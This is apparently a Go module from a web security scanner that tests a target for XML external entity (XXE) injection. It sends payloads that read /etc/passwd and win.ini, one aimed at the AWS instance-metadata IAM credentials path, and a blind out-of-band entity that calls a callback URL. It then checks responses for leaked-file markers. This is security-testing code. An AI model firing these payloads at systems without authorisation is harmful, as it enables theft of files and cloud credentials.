package core

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"strings"
	"sync/atomic"
	"time"
)

type XMLExternalEntityInjectionXxeResult = ProbeResult

// XMLExternalEntityInjectionXxe executes the xml_external_entity_injection_xxe security technique.
type XMLExternalEntityInjectionXxe struct {
	BaseModule
	Target  string
	results []XMLExternalEntityInjectionXxeResult
	OOB     *OOBManager

	attemptedProbes int64
	failedProbes    int64
}

// NewXMLExternalEntityInjectionXxe creates a new instance.
func NewXMLExternalEntityInjectionXxe(target string) *XMLExternalEntityInjectionXxe {
	return &XMLExternalEntityInjectionXxe{
		BaseModule: BaseModule{
			Client:     NewHTTPClient(10 * time.Second),
			MaxThreads: 5,
		},
		Target: EnsureHTTPPrefix(target),
	}
}

var xxePayloads = []string{
	`<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>`,
	`<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///c:/windows/win.ini'>]><root>&test;</root>`,
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]><foo>&xxe;</foo>`,
}

// xxeOOBPayloadTemplate is a blind-XXE parameter entity: when the parser
// resolves %remote, the OOB receiver logs the interaction even though no data
// is echoed back into the response. %%OOB_URL%% is substituted per run with
// the full payload URL returned by GenerateOOBPayload (already host/id shaped).
var xxeOOBPayloadTemplate = `<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "%%OOB_URL%%">%remote;]><root>x</root>`

// xxeBaselineDoc is a benign document sent with the same method, path and
// content type as the payload requests, used to filter markers that already
// appear in ordinary responses (cloud metadata docs, config guides).
const xxeBaselineDoc = `<?xml version="1.0"?><root>probe</root>`

// xxeBodyContainsMarker reports whether a response body carries one of the
// signatures for successful LFI or SSRF via XXE.
func xxeBodyContainsMarker(body string) bool {
	return strings.Contains(body, "root:x:0:0:") ||
		strings.Contains(strings.ToLower(body), "[extensions]") ||
		strings.Contains(body, "ami-id") // AWS metadata indicator
}

func (m *XMLExternalEntityInjectionXxe) Execute(ctx context.Context) ([]XMLExternalEntityInjectionXxeResult, error) {
	m.Mu.Lock()
	m.results = make([]XMLExternalEntityInjectionXxeResult, 0)
	m.Mu.Unlock()

	// Reset probe counters so repeated Execute calls never inherit a
	// stale failure ratio from a previous run.
	atomic.StoreInt64(&m.attemptedProbes, 0)
	atomic.StoreInt64(&m.failedProbes, 0)

	jobs := make([]string, 0, len(xxePayloads)+1)
	jobs = append(jobs, xxePayloads...)
	jobs = append(jobs, xxeOOBPayloadTemplate)

	err := runPool(ctx, m.MaxThreads, jobs, func(payloadTemplate string) {
		if strings.Contains(payloadTemplate, "%%OOB_URL%%") {
			if m.OOB == nil {
				return
			}
			oobURL, oobID := m.OOB.GenerateOOBPayload()
			if oobURL == "" || oobID == "" {
				return
			}
			if !strings.HasPrefix(oobURL, "http://") && !strings.HasPrefix(oobURL, "https://") {
				oobURL = "http://" + oobURL
			}
			payload := strings.ReplaceAll(payloadTemplate, "%%OOB_URL%%", oobURL)
			m.testPayload(ctx, payload, oobID)
		} else {
			m.testPayload(ctx, payloadTemplate, "")
		}
	})
	m.appendInconclusiveIfAllProbesFailed()
	if err != nil {
		return m.results, err
	}
	return m.results, nil
}

// appendInconclusiveIfAllProbesFailed emits an inconclusive summary row when
// every dispatched payload request failed, so an unreachable target is never
// reported as a clean scan.
func (m *XMLExternalEntityInjectionXxe) appendInconclusiveIfAllProbesFailed() {
	m.Mu.Lock()
	defer m.Mu.Unlock()
	if len(m.results) > 0 {
		return
	}
	appendAllProbesFailedRow(&m.results, m.Target,
		formatEvidenceDetail(EvidenceWeak, "All XXE payload requests failed with transport errors or HTTP error responses; target reachability could not be established."),
		atomic.LoadInt64(&m.attemptedProbes), atomic.LoadInt64(&m.failedProbes))
}

func (m *XMLExternalEntityInjectionXxe) testPayload(ctx context.Context, payload string, oobID string) {
	atomic.AddInt64(&m.attemptedProbes, 1)

	req, err := http.NewRequestWithContext(ctx, "POST", m.Target, bytes.NewBuffer([]byte(payload)))
	if err != nil {
		atomic.AddInt64(&m.failedProbes, 1)
		return
	}
	req.Header.Set("Content-Type", "application/xml")
	// No vector-shaped input here; a zero InputVector still carries the plain
	// session-cookie attach (the merge branch only fires for Cookie headers).
	m.BaseModule.AttachSessionCookies(req, InputVector{})

	resp, err := m.Client.Do(req)
	if err != nil {
		atomic.AddInt64(&m.failedProbes, 1)
		return
	}
	defer resp.Body.Close()

	// A 4xx/5xx response means the parser rejected the document outright, so it
	// counts as an unusable probe; judging still proceeds in case the error
	// body leaks marker content (results short-circuit the summary below).
	if resp.StatusCode >= http.StatusBadRequest {
		atomic.AddInt64(&m.failedProbes, 1)
	}

	bodyBytes, err := ReadBoundedBody(resp.Body, MaxResponseBodyBytes)
	if err != nil {
		atomic.AddInt64(&m.failedProbes, 1)
		return
	}
	bodyStr := string(bodyBytes)

	// Baseline POST with a benign document on the same path and content type:
	// a marker that already appears in the unmodified response (cloud metadata
	// docs, config documentation) is not proof of file/URL retrieval.
	baseReq, err := http.NewRequestWithContext(ctx, "POST", m.Target, bytes.NewBuffer([]byte(xxeBaselineDoc)))
	if err != nil {
		atomic.AddInt64(&m.failedProbes, 1)
		return
	}
	baseReq.Header.Set("Content-Type", "application/xml")
	m.BaseModule.AttachSessionCookies(baseReq, InputVector{})

	baseResp, err := m.Client.Do(baseReq)
	if err != nil {
		atomic.AddInt64(&m.failedProbes, 1)
		return
	}
	baseBytes, err := ReadBoundedBody(baseResp.Body, MaxResponseBodyBytes)
	baseResp.Body.Close()
	if err != nil {
		atomic.AddInt64(&m.failedProbes, 1)
		return
	}
	baseStr := string(baseBytes)

	if oobID != "" && m.OOB != nil {
		if hits := m.PollOOBHits(ctx, m.OOB, oobID, oobPollInterval, oobPollWindow); len(hits) > 0 {
			for _, h := range hits {
				m.RecordFullPoC(oobHitDescription(oobID, h), GenerateCurlCommand(req, nil), bodyStr, resp.StatusCode)
			}
			// A callback is the confirming true condition against the
			// no-callback control: confirmed only when the interaction fired.
			if oobEvidenceTier(oobID, hits) == EvidenceConfirmed {
				m.Mu.Lock()
				summary := fmt.Sprintf("OOB interaction observed for XXE parameter entity (id: %s).", oobID)
				detail := formatEvidenceDetail(EvidenceConfirmed, summary)
				m.RecordFullPoC(detail, GenerateCurlCommand(req, nil), bodyStr, resp.StatusCode)
				m.results = append(m.results, XMLExternalEntityInjectionXxeResult{
					Target: m.Target,
					Status: statusFromEvidence(EvidenceConfirmed, false),
					Detail: detail,
				})
				m.Mu.Unlock()
			}
			return
		}
	}

	// Signatures for successful LFI or SSRF via XXE; the marker must be absent
	// from the benign baseline response before it counts.
	if xxeBodyContainsMarker(bodyStr) && !xxeBodyContainsMarker(baseStr) {
		m.Mu.Lock()
		summary := "XXE vulnerability detected. Sensitive data retrieved."
		detail := formatEvidenceDetail(EvidenceConfirmed, summary)
		m.RecordFullPoC(detail, GenerateCurlCommand(req, nil), bodyStr, resp.StatusCode)
		m.results = append(m.results, XMLExternalEntityInjectionXxeResult{
			Target: m.Target,
			Status: statusFromEvidence(EvidenceConfirmed, false),
			Detail: detail,
		})
		m.Mu.Unlock()
	}
}

func init() {
	RegisterModule("xml_external_entity_injection_xxe", func(payload map[string]any, onLog func(string)) (ExecutableModule, error) {

		target := PayloadString(payload, "url", "")
		onLog(fmt.Sprintf("Starting XMLExternalEntityInjectionXxe on: %s", target))

		tester := NewXMLExternalEntityInjectionXxe(target)

		return ModuleWrapper{
			Module: tester,
			ExecuteFunc: func(ctx context.Context) (any, error) {
				if oob := startModuleOOB(payload, onLog, "Proceeding with in-band only."); oob != nil {
					tester.OOB = oob
					defer oob.StopOOBReceiver()
				}
				return tester.Execute(ctx)
			},
		}, nil
	})
}
